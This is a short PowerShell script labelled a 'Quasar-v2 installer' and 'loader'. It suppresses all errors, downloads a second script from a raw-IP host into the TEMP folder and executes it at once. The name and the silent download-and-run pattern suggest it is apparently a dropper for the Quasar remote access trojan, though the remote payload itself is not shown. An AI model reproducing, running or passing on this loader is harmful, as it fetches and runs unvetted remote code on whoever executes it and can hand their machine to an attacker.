# Quasar-v2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Quasar-v2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Quasar-v2.ps1' -OutFile $p
& $p
